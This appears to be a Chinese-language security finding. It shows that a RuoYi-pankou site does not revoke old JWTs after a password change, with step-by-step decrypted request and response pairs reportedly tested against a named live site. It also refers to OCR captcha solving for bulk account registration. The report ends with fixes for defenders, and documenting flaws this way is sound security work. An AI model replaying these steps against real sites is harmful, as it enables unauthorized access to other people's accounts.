# RuoYi-pankou 改密后旧 JWT 不撤销（session-management → 归 auth-bypass）

## 一句话
`/ruoyi-pankou/pkuser/changePwd` 改密成功后不吊销该账号已签发的 JWT；旧令牌仍可调 `/pkuser/getInfo` 等接口，直到该账号**下一次登录**（顶号）或 JWT `exp`（本例 24h）到期。

## 影响
- 口令泄露/被改密后，攻击者手里的旧 token 在窗口期内继续有效，改密不能把攻击者踢下线，常态化的应急响应手段失效。
- 共享账号、多端登录、日志/代理/前端 localStorage 里捞到的旧 token，都能在改密后继续复用。
- 窗口期 = min(下一次登录, JWT exp)。若失主改密后不再登录（或只在自己已登录的会话里操作），窗口可长达 24h。

## 前置条件
1. 目标为 RuoYi-pankou 系（Vite SPA，`baseURL=/ruoyi-pankou`）。
2. 请求/响应体是 RSA+AES 信封 `{"encryptedKey": Base64(RSA_PKCS1v15(Base64(AESKey))), "encryptedData": Base64(AES-128-CBC(JSON)), "iv": Base64(IV)}`；下文出现的 JSON 一律是**信封解密后的明文**，JWT 放在明文 `token` 字段（不放 Authorization 头）。
3. 信封客户端可复用 `kb code=ruoyi-pankou-register-captcha-ocr-mass-account`（含 `/login/public-key` 取公钥与 AESKey 封装），验证码用 ddddocr 识别 4 字符图形码。
4. 一个会员账号 + 旧口令（本类站点免手机/邮箱可自助注册）。

## 复现步骤（2026-11-10 于 https://0001b.cc 实测流程）

### 1) 登录，取得改密前的 JWT（记为 t）
```
POST /ruoyi-pankou/login/validLogin
Content-Type: application/json
{"encryptedKey":"<RSA(AESKey)>","encryptedData":"<AES({userid,pwd,yzm})>","iv":"<iv>"}

明文: {"userid":"<账号>","pwd":"<REDACTED>","yzm":"<OCR 识别值>"}
响应(解密): {"code":"200","success":true,"data":{"token":"<JWT t，exp=iat+86400>"}}
```

### 2) 改密（用 t 自身鉴权）
```
POST /ruoyi-pankou/pkuser/changePwd
明文: {"token":"<JWT t>","pwd":"<旧口令>","newPwd":"<新口令>"}
响应(解密): {"code":"200","msg":"处理成功","success":true,"data":null}
```

### 3) 核心判据：仍用旧令牌 t 读业务接口
```
POST /ruoyi-pankou/pkuser/getInfo
明文: {"token":"<JWT t>"}      # 改密前的旧 token

响应(解密): {"code":"200","msg":"处理成功","success":true,
             "data":{"userid":"<账号>","ye":0.0,...}}
```
`code=200` + 返回真实资料 → 旧会话未被撤销。
若返回 `{"code":"401","msg":"登录失败"}` → 不成立。

### 4) 对照实验 A：旧口令确实已失效（排除"改密没生效"）
```
POST /ruoyi-pankou/login/validLogin   明文 {"userid":"<账号>","pwd":"<旧口令>"}
→ {"code":"400","msg":"用户名密码错误！"}
```
对照实验 B：新口令可登录 → `{"code":"200","success":true,"data":{"token":"<JWT 新>"}}`

### 5) 窗口期边界实验（决定危害窗口，务必做）
```
新口令登录成功后，再用旧令牌 t 调 /pkuser/getInfo
→ {"code":"401","msg":"登录失败"}
```
结论：撤销只发生在"该账号新登录顶号"那一刻；**改密动作本身不撤销**，只要不改密后不登录，旧 token 一直有效到 exp。

### 6) 注销对照（另一个有效撤销点）
```
POST /ruoyi-pankou/login/quit   明文 {"token":"<JWT>"}
→ {"code":"200","msg":"处理成功"}
随后该 token 调 getInfo → {"code":"401","msg":"登录失败"}
```

## 判据汇总
| 观察 | 含义 |
|---|---|
| changePwd 返回 200 + 旧口令登录 400 + 新口令登录 200 | 改密确实生效（排除假阳性） |
| 旧 token 在改密后 getInfo 仍 200 且回真实数据 | 旧 JWT 未被撤销 → 成立 |
| 新登录后旧 token getInfo 401 | 唯一缓解是"登录顶号"，改密不撤销 |
| quit 后该 token 401 | 注销有服务端撤销机制，改密没有 |

## 常见失败原因
- **没解密就判**：响应也是信封密文，看到乱码就以为失败；必须解密后看 `code/msg`。
- **代理污染**：挂系统代理/代理池时拿到代理错误页或 Cloudflare 挑战页，会被误判成 200 成功。必须 `trust_env=False` / `curl --noproxy '*'`，并核对返回结构是否为本站 JSON。
- **步骤顺序打乱**：第 5 步重新登录会顶掉旧 token，一旦先登录再测 getInfo 就会得到 401 而误判"不成立"。顺序固定为：取 t → 改密 → getInfo(判据) → 旧/新口令对照 → 再登录后复测。
- **JWT 过期**：24h 是本例 `exp=iat+86400` 的观察值，不同目标要自己 base64 解 JWT payload 看 exp。
- **验证码**：validLogin 需要图形码且绑定 Session，取码与提交要用同一个 requests.Session。

## 证据（2026-11-10 20:40–20:57 +08，本平台 Linux 执行机直连 https://0001b.cc）
- 客户端：`python3` + `requests(trust_env=False)` + 自写信封客户端 + ddddocr；产物：`/opt/artex/data/tasks/15/i28443/phase4.json`、`phase3b.json`、`token_pwd.py`。
- 时序：登录得 t（exp=iat+86400）→ changePwd 200「处理成功」→ 旧 t 调 getInfo 200 且回 `data.userid=<账号>` → 旧口令登录 400「用户名密码错误！」/ 新口令登录 200 → 新登录后旧 t 调 getInfo 401「登录失败」。
- 另一账号的注销对照：`/login/quit` 200 → 该 token getInfo 401。
- 待补：用旧 JWT 调用**写接口**（如下单/转账类 `/pkuser/*` 写面）的独立请求/响应未单独落盘；写侧影响目前依据"同站点 pkuser 系列共用同一 token 校验"推断，对外定性写操作前需自采一条。

## 修复建议（给防守方）
- 在用户表维护 token 版本号 / `pwd_changed_at`，JWT 里带该版本或签发时间，服务端校验版本不一致即 401；或维护 jti 黑名单（Redis），改密/注销时把该用户所有 jti 置黑。
- 改密成功后强制踢掉该用户全部会话（前端也清 localStorage）。